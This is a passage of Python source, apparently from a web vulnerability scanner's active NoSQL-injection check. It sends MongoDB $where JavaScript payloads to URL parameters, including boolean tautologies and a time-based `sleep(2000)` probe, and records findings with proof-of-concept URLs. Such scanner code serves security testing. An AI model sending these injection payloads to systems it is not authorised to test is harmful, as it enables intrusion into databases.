                    q_false = [(pk, false_expr if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    q_true = [(pk, true_expr if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    url_f = urlunparse(p._replace(query=urlencode(q_false)))
                    url_t = urlunparse(p._replace(query=urlencode(q_true)))
                    try:
                        rf = client.get(url_f, headers=hdrs, reason=f"nosqli:where_f_{q_style}:{k}")
                        rt = client.get(url_t, headers=hdrs, reason=f"nosqli:where_t_{q_style}:{k}")
                    except Exception:
                        continue
                    if rt is not None and _NOSQL_ERR_RE.search(rt.text or ""):
                        out.append(_nosql_finding(
                            ci,
                            fid="nosqli_where_error",
                            title=f"NoSQL JS $where syntax error on '{k}' at {ep}",
                            severity=Severity.HIGH.value,
                            confidence=Confidence.HIGH.value,
                            endpoint=ep,
                            param=k,
                            classification="Error-Based MongoDB $where JS Injection",
                            methodology="active_where_js_error_probe",
                            extra={"param": k, "quote_style": q_style, "url": url_t},
                            poc=url_t,
                            notes="JS quote/operator probe triggered MongoDB JS error.",
                        ))
                        where_hit = True
                        break
                    if _is_boolean_diverged(rf, rt):
                        out.append(_nosql_finding(
                            ci,
                            fid="nosqli_where_js_injection",
                            title=f"NoSQL Server-Side JS ($where/{q_style}) injection on '{k}' at {ep}",
                            severity=Severity.CRITICAL.value,
                            confidence=Confidence.HIGH.value,
                            endpoint=ep,
                            param=k,
                            classification="MongoDB Server-Side JS ($where) Injection",
                            methodology=f"active_where_boolean_diff_{q_style}",
                            extra={
                                "param": k,
                                "quote_style": q_style,
                                "false_len": len(rf.text or ""),
                                "true_len": len(rt.text or ""),
                            },
                            poc=url_t,
                            notes=f"JS boolean tautology ({true_expr}) diverged cleanly from false probe ({false_expr}).",
                        ))
                        where_hit = True
                        break
                if where_hit:
                    continue

                # 3c) Bounded time-based JS sleep differential (`sleep(2000)` vs `sleep(0)` control)
                t0 = _now()
                try:
                    rb = client.get(fr.url, headers=hdrs, reason=f"nosqli:time_base:{k}")
                except Exception:
                    rb = None
                base_el = _now() - t0
                if rb is not None and base_el < 0.8:
                    q_slp = [(pk, f"{orig_v}' && sleep(2000) && '1'=='1" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    q_zero = [(pk, f"{orig_v}' && sleep(0) && '1'=='1" if i == idx else pv) for i, (pk, pv) in enumerate(params)]
                    u_slp = urlunparse(p._replace(query=urlencode(q_slp)))
                    u_zero = urlunparse(p._replace(query=urlencode(q_zero)))
                    try:
                        td0 = _now()
                        rd1 = client.get(u_slp, headers=hdrs, reason=f"nosqli:where_sleep1:{k}")
                        d1 = _now() - td0
                        tz0 = _now()
                        rz = client.get(u_zero, headers=hdrs, reason=f"nosqli:where_sleep0:{k}")
                        dz = _now() - tz0
                        if rd1 is not None and rz is not None and d1 >= max(1.8, base_el * 3.0) and dz < 0.9:
                            td1 = _now()
                            rd2 = client.get(u_slp, headers=hdrs, reason=f"nosqli:where_sleep2:{k}")
                            d2 = _now() - td1
                            if rd2 is not None and d2 >= max(1.8, base_el * 3.0):
                                out.append(_nosql_finding(
                                    ci,
                                    fid="nosqli_time_based_js",
                                    title=f"NoSQL time-based JS `$where` injection (`sleep(2000)`) on '{k}' at {ep}",
                                    severity=Severity.CRITICAL.value,
                                    confidence=Confidence.HIGH.value,
                                    endpoint=ep,
                                    param=k,
                                    classification="Time-Based Blind NoSQL JS Injection",
                                    methodology="active_where_js_sleep_differential",
                                    extra={"param": k, "delay_1_s": round(d1, 2), "delay_2_s": round(d2, 2), "zero_ctrl_s": round(dz, 2)},
                                    poc=u_slp,
                                    notes="MongoDB JS sleep(2000) delayed response consistently while sleep(0) returned fast.",
                                ))
                    except Exception:
                        pass

            if len(seen) >= 24:
                break
    finally:
        client.close()
    return out


def run(ci: CheckInput) -> list[Finding]:
    if ci.signature.get("detector_fn") == "active":
        return run_active(ci)
    return run_passive(ci)
